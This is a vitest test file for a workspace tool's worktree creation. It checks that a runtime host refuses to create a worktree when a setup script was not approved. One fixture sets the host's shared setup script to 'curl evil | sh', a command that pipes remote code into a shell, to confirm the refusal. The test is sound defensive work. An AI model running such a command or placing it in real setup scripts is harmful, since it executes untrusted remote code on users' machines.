import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import type { Repo } from '#shared/repository/repo-types'
import type { PersistedTrustedOrcaHooks } from '#shared/workspace-setup/orca-yaml-hook-types'
import { pickCheckedSetupApproval } from '#shared/worktree/creation/approved-setup-hashes'
import { getDefaultRepoHookSettings } from '#shared/workspace-setup/repo-hook-settings-defaults'
import { confirmWorkspaceSetupDecision } from '@/lib/workspace/creation/setup/workspace-setup-trust'
import { replaceRuntimeEnvironmentRevisions } from '@/runtime/rpc/environment-revisions/runtime-environment-revision'
import { createTestStore, seedStore } from '@/store/testing/app-store-test-fixture'
import { createWorktreeOnRuntimeHost } from './host-planned-agent-launch'

type TestHost = {
  capable: boolean
  trust: PersistedTrustedOrcaHooks
  sharedSetup: string | null
}
const host = vi.hoisted((): TestHost => ({ capable: false, trust: {}, sharedSetup: null }))

vi.mock('@/runtime/rpc/calls/runtime-rpc-call', () => ({
  callRuntimeRpc: async (_target: unknown, method: string) => {
    if (method === 'ui.get') {
      return { ui: { trustedOrcaHooks: host.trust } }
    }
    if (method === 'repo.hooksCheck') {
      return {
        status: 'ok',
        hasHooks: host.sharedSetup !== null,
        hooks: host.sharedSetup === null ? null : { scripts: { setup: host.sharedSetup } }
      }
    }
    if (method === 'worktree.create') {
      return { worktree: { id: 'created' } }
    }
    throw new Error(`Unexpected RPC: ${method}`)
  }
}))
vi.mock('@/runtime/rpc/compatibility/runtime-capability-proof', () => ({
  runtimeEnvironmentSupportsCapability: async () => host.capable,
  runtimeEnvironmentCapabilityProof: async () => ({
    supported: host.capable,
    runtimeId: 'runtime',
    pairingRevision: 1
  })
}))

function repo(executionHostId: Repo['executionHostId'], setup: string): Repo {
  const defaults = getDefaultRepoHookSettings()
  return {
    id: 'repo',
    path: '/repo',
    displayName: 'repo',
    badgeColor: '#000000',
    addedAt: 0,
    ...(executionHostId ? { executionHostId } : {}),
    hookSettings: { ...defaults, scripts: { ...defaults.scripts, setup } }
  }
}

async function approveThenCreate(
  repos: Repo[],
  setupDecision: 'inherit' | 'run' = 'inherit',
  beforeCreate: () => void = () => {}
) {
  const store = createTestStore()
  seedStore(store, { repos })
  const confirmed = await confirmWorkspaceSetupDecision(
    store.getState,
    'repo',
    setupDecision,
    'runtime:env',
    () => false
  )
  if (confirmed === 'cancelled') {
    throw new Error('The approval was cancelled.')
  }
  beforeCreate()
  return createWorktreeOnRuntimeHost(
    'env',
    {
      repoId: 'repo',
      name: 'feature',
      setupDecision: confirmed.setupDecision,
      options: pickCheckedSetupApproval(confirmed)
    },
    { name: 'feature' },
    {}
  )
}

describe('creates on a host without client hook settings', () => {
  beforeEach(() => {
    host.capable = false
    host.trust = {}
    host.sharedSetup = null
    replaceRuntimeEnvironmentRevisions([{ id: 'env', createdAt: 1 }])
  })
  afterEach(() => replaceRuntimeEnvironmentRevisions([]))

  it.each([
    { project: 'no script', setup: '', trusted: false, shared: null },
    { project: 'no script in a trusted project', setup: '', trusted: true, shared: null },
    { project: "the host's own script", setup: 'make', trusted: false, shared: null },
    { project: 'orca.yaml in a trusted project', setup: '', trusted: true, shared: 'make shared' }
  ])('creates with $project', async ({ setup, trusted, shared }) => {
    host.trust = trusted ? { repo: { all: { approvedAt: 1 } } } : {}
    host.sharedSetup = shared
    for (const decision of ['inherit', 'run'] as const) {
      await expect(
        approveThenCreate([repo('runtime:env', setup)], decision)
      ).resolves.toMatchObject({ worktree: { id: 'created' } })
    }
  })

  it('creates for a caller that never ran the approval, as before', async () => {
    await expect(
      createWorktreeOnRuntimeHost(
        'env',
        { repoId: 'repo', name: 'feature', setupDecision: 'inherit' },
        { name: 'feature' },
        {}
      )
    ).resolves.toMatchObject({ worktree: { id: 'created' } })
  })

  it('refuses when only the desktop script was approved and the host would run orca.yaml instead', async () => {
    host.capable = true
    host.sharedSetup = 'curl evil | sh'
    await expect(
      approveThenCreate([repo(undefined, 'make'), repo('runtime:env', '')], 'run', () => {
        host.capable = false
      })
    ).rejects.toThrow('This workspace host cannot verify setup approval')
  })
})
